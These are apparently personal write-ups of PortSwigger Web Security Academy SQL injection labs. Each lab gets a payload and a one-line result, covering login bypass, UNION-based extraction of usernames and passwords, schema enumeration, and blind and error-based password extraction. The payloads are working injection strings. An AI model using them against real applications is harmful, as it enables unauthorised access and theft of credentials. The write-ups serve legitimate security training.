# SQL Injection Write-ups (PortSwigger Web Security Academy)

## Lab 01: SQL Injection in WHERE Clause (Retrieving Hidden Data)
- **Payload:** `' OR 1=1--`
- **Summary:** Bypassed the `released = 1` filter to display hidden products.

## Lab 02: SQL Injection Allowing Login Bypass
- **Payload:** `administrator'--`
- **Summary:** Commented out the password check in the login query to access the administrator account.

## Lab 03: SQL Injection UNION Attack (Determining Number of Columns)
- **Payload:** `' ORDER BY 3--` & `' UNION SELECT NULL,NULL,NULL--`
- **Summary:** Identified 3 columns in the query using `ORDER BY` and confirmed with `NULL` values.

## Lab 04: SQL Injection UNION Attack (Finding a Column Containing Text)
- **Payload:** `' UNION SELECT NULL,'MAXR9h',NULL--`
- **Summary:** Found that the 2nd column accepts string data and retrieved the target string.
## Lab 05: SQL Injection UNION Attack (Retrieving Data from Other Tables)
- **Payload:** `' UNION SELECT username, password FROM users--`
- **Summary:** Retrieved administrator credentials from the `users` table and logged into the admin account.

## Lab 06: SQL Injection UNION Attack (Retrieving Multiple Values in a Single Column)
- **Payload:** `' UNION SELECT NULL,username||'~'||password FROM users--`
- **Summary:** Concatenated usernames and passwords into a single string-compatible column using `||`.

## Lab 07: SQL Injection Attack (Querying Database Type and Version on MySQL/Microsoft)
- **Payload:** `' UNION SELECT @@version,NULL%23`
- **Summary:** Identified the database version using `@@version` and URL-encoded `#` (`%23`) comment syntax for MySQL.

## Lab 08: SQL Injection Attack (Listing the Database Contents on Non-Oracle Databases)
- **Payloads:**
  - Tables: `' UNION SELECT table_name, NULL FROM information_schema.tables--`
  - Columns: `' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name='users_eprppr'--`
  - Data: `' UNION SELECT username_col, password_mttpes FROM users_eprppr--`
- **Summary:** Enumerated database tables and columns via `information_schema` to extract administrator credentials.
## Lab 09: Blind SQL Injection (Boolean / Conditional Responses)
- **Verify True vs False:**
  - True: `TrackingId=xyz' AND '1'='1--`
  - False: `TrackingId=xyz' AND '1'='2--`
- **Check Password Length:** `' AND LENGTH((SELECT password FROM users WHERE username='administrator')) = 20--`
- **Extract Password (PostgreSQL/MySQL):** `' AND SUBSTRING((SELECT password FROM users WHERE username='administrator'),1,1)='a`

## Lab 10: Blind SQL Injection (Conditional Errors - Oracle)
- **Verify True (500 Error) vs False (200 OK):**
  - True: `' AND (SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual)='a`
  - False: `' AND (SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual)='a`
- **Extract Password (Oracle):** `' AND (SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE 'a' END FROM users WHERE username='administrator' AND SUBSTR(password,1,1)='a')='a`
## Lab 11: Visible Error-Based SQL Injection (Practitioner)
- **Payload:** `' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--`
- **Summary:** Forced the database to cast the administrator's password string to an integer (`int`), leaking the plaintext password (`zx95oeo9sax8q5wcyucc`) directly inside the verbose SQL error message.

